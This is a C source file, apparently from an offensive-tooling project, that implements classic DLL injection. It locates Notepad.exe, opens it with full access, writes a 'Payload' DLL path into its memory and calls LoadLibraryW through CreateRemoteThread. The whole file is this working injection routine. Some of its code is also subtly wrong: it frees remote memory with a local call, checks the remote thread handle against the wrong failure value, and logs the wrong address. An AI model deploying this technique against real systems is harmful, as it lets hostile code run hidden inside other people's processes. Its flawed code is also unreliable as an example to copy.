#include "DllInjector.h"

HANDLE
FetchRemoteProcessHandle
(
	_In_ LPCWSTR TargetProcess
)
{

	HANDLE			SnapHandle		= NULL;
	HANDLE			ProcessHandle	= NULL;
	PROCESSENTRY32W pe32			= { 0 };

	pe32.dwSize = sizeof(pe32);

	if ((SnapHandle = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)) == NULL)
	{
		PRINT_ERROR("CreateToolhelp32Snapshot");
		return NULL;
	}

	if (!Process32FirstW(SnapHandle, &pe32))
	{
		PRINT_ERROR("Process32FirstW");
		CloseHandle(SnapHandle);
		return NULL;
	}

	do
	{
		if (_wcsicmp(pe32.szExeFile, TargetProcess) == 0)
		{

			if ((ProcessHandle = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pe32.th32ProcessID)) == NULL)
			{
				PRINT_ERROR("OpenProcess");
				CloseHandle(SnapHandle);
				return NULL;
			}

			CloseHandle(SnapHandle);

			return (ProcessHandle != NULL) ? ProcessHandle : NULL;

			break;
		}

	} while (Process32NextW(SnapHandle, &pe32));


	if (SnapHandle != NULL && SnapHandle != INVALID_HANDLE_VALUE)
		CloseHandle(SnapHandle);

	return NULL;

}

BOOLEAN
DllInjection
(
	_In_ LPCWSTR Payload,
	_In_ SIZE_T PayloadSize
)
{

	BOOL	State				= TRUE;

	HANDLE	ProcessHandle		= NULL;
	PVOID	PayloadBuffer		= NULL;
	PVOID   ThreadHandle		= NULL;
	PVOID	FunctionAddress		= NULL;

	SIZE_T  BytesWritten		= 0;

	if ((FunctionAddress = GetProcAddress(GetModuleHandleW(L"Kernel32.dll"), "LoadLibraryW")) == NULL)
	{
		PRINT_ERROR("GetProcAddress");
		return FALSE;
	}

	if ((ProcessHandle = FetchRemoteProcessHandle(L"Notepad.exe")) == NULL)
	{
		PRINT_ERROR("FetchRemoteProcessHandle");
		return FALSE;
	}

	if ((PayloadBuffer = VirtualAllocEx(ProcessHandle, NULL, PayloadSize, (MEM_COMMIT | MEM_RESERVE), PAGE_READWRITE)) == NULL)
	{
		PRINT_ERROR("VirtualAllocEx");
		State = FALSE; goto _END_FUNC;
	}

	INFO("Successfully allocated %zu Bytes to PayloadBuffer!", PayloadSize);

	if (!WriteProcessMemory(ProcessHandle, PayloadBuffer, (LPCVOID)Payload, PayloadSize, &BytesWritten))
	{
		PRINT_ERROR("WriteProcessMemory");
		State = FALSE; goto _END_FUNC;
	}

	INFO("Base Address --> [0x%p] Buffer Address --> {0x%p]", PayloadBuffer, (PVOID)&Payload);

	if ((ThreadHandle = CreateRemoteThread(ProcessHandle, NULL, 0, (LPTHREAD_START_ROUTINE)FunctionAddress, PayloadBuffer, 0, 0)) == INVALID_HANDLE_VALUE)
	{
		PRINT_ERROR("CreateRemoteThreadEx");
		State = FALSE; goto _END_FUNC;
	}

	INFO("Waiting For Thread To Finish Executing...");

	WaitForSingleObject(ThreadHandle, INFINITE);

	OKAY("DONE!");

_END_FUNC:

	if (ThreadHandle != NULL && ThreadHandle != INVALID_HANDLE_VALUE)
		CloseHandle(ThreadHandle);

	if (ProcessHandle != NULL && ProcessHandle != INVALID_HANDLE_VALUE)
		CloseHandle(ProcessHandle);

	if (PayloadBuffer != NULL)
		VirtualFree(PayloadBuffer, 0, MEM_RELEASE);

	return State;

}